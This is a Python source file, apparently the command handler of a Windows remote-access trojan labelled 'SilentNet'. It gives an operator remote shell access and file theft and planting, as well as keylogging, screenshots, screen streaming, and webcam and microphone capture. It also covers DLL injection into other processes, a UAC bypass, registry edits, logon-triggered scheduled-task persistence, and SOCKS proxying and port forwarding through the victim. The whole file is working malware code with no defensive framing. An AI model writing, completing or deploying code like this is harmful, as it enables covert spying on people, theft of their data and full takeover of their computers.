import os, json, base64, subprocess, tempfile, socket, threading, time
import net, win, stream

PTY = {"proc": None}

def run(cmd, a):
    if cmd == "shell":
        return win.run(a.get("line", "whoami"))
    if cmd == "ls":
        return "\n".join(sorted(os.listdir(a.get("path") or os.path.expanduser("~")))[:600])
    if cmd == "ls_json":
        p = a.get("path") or os.path.expanduser("~")
        items = []
        with os.scandir(p) as it:
            for e in it:
                try:
                    items.append({"n": e.name, "d": e.is_dir(),
                                  "s": 0 if e.is_dir() else e.stat().st_size})
                except Exception: pass
        items.sort(key=lambda x: (not x["d"], x["n"].lower()))
        return json.dumps({"path": p, "items": items,
                           "parent": os.path.dirname(p.rstrip("\\/"))})
    if cmd == "read_chunk":
        p = a["path"]; off = int(a.get("offset", 0)); ln = int(a.get("len", 524288))
        size = os.path.getsize(p)
        with open(p, "rb") as fh:
            fh.seek(off); data = fh.read(ln)
        return json.dumps({"data": base64.b64encode(data).decode(), "size": size})
    if cmd == "write_chunk":
        p = a["path"]; off = int(a.get("offset", 0))
        os.makedirs(os.path.dirname(p) or ".", exist_ok=True)
        mode = "r+b" if os.path.exists(p) else "wb"
        with open(p, mode) as fh:
            fh.seek(off); fh.write(base64.b64decode(a["b64"]))
        return "ok %d" % off
    if cmd == "del":
        import shutil
        p = a["path"]
        shutil.rmtree(p) if os.path.isdir(p) else os.remove(p)
        return "deleted"
    if cmd == "rename":
        os.rename(a["path"], a["to"]); return "renamed"
    if cmd == "getfile":
        return base64.b64encode(open(a["path"], "rb").read(4 * 1024 * 1024)).decode()
    if cmd == "putfile":
        os.makedirs(os.path.dirname(a["path"]) or ".", exist_ok=True)
        open(a["path"], "wb").write(base64.b64decode(a["b64"]))
        return "written"
    if cmd == "screenshot":
        return stream.screenshot_b64()
    if cmd == "sysinfo":
        import platform, getpass
        return json.dumps({"host": socket.gethostname(), "user": getpass.getuser(),
                           "os": platform.platform(), "cwd": os.getcwd()}, indent=1)
    if cmd == "cd":
        os.chdir(a["path"]); return os.getcwd()
    if cmd == "msgbox":
        import ctypes
        ctypes.windll.user32.MessageBoxW(0, a.get("text", "hola"), "SilentNet", 0x40)
        return "shown"
    if cmd == "inject":
        return "ok" if win.inject(a["pid"], a["dll"]) else "fail"
    if cmd == "uac":
        return "ok" if win.uac_bypass(a.get("cmd", "cmd.exe")) else "fail"
    if cmd == "ps":
        return json.dumps(win.ps_list())
    if cmd == "kill_pid":
        win.run("taskkill /F /PID %s" % a["pid"]); return "killed"
    if cmd == "start":
        subprocess.Popen(a["path"], shell=True, creationflags=win.no_window())
        return "started"
    if cmd == "svc_list":
        return json.dumps(win.svc_list())
    if cmd in ("svc_start", "svc_stop", "svc_restart"):
        act = {"svc_start": "start", "svc_stop": "stop", "svc_restart": "restart"}[cmd]
        return win.run('sc %s "%s"' % (act, a["name"]))
    if cmd == "reg_read":
        try:
            v = win.reg_read(a["hive"], a["subkey"], a.get("value", ""))
            return json.dumps(v) if not isinstance(v, str) else v
        except Exception as e:
            return "ERR " + str(e)
    if cmd == "reg_write":
        win.reg_write(a["hive"], a["subkey"], a["value"], a["data"]); return "ok"
    if cmd == "reg_del":
        import winreg
        winreg.DeleteKey(win.HIVES[a["hive"]], a["subkey"]); return "deleted"
    if cmd == "task_list":
        return json.dumps(win.task_list())
    if cmd == "task_add":
        return win.run('schtasks /create /tn "%s" /tr "%s" /sc %s /st %s /f'
                       % (a["name"], a["cmd"], a.get("sched", "ONLOGON"), a.get("time", "00:00")))
    if cmd == "task_del":
        return win.run('schtasks /delete /tn "%s" /f' % a["name"])
    if cmd == "pty_open":
        PTY["proc"] = stream.pty_open(); return "open"
    if cmd == "pty_in":
        return stream.pty_write(a.get("data", ""))
    if cmd == "pty_close":
        stream.pty_close(); return "closed"
    if cmd == "stream_start":
        return stream.stream_start(int(a.get("fps", 2)), int(a.get("w", 800)))
    if cmd == "stream_stop":
        return stream.stream_stop()
    if cmd == "keylog_start":
        return stream.keylog_start()
    if cmd == "keylog_stop":
        return stream.keylog_stop()
    if cmd == "webcam":
        return stream.webcam()
    if cmd == "mic":
        return stream.mic(int(a.get("secs", 5)))
    if cmd == "socks_start":
        return stream.socks_start(int(a.get("port", 1080)))
    if cmd == "socks_stop":
        return stream.socks_stop()
    if cmd == "forward":
        return stream.forward(int(a["lport"]), a["rhost"], int(a["rport"]))
    if cmd == "forward_stop":
        return stream.forward_stop(int(a["lport"]))
    if cmd == "kill":
        threading.Thread(target=lambda: (time.sleep(1.0), os._exit(0)),
                         daemon=True).start()
        return "bye"
    return "unknown: " + cmd
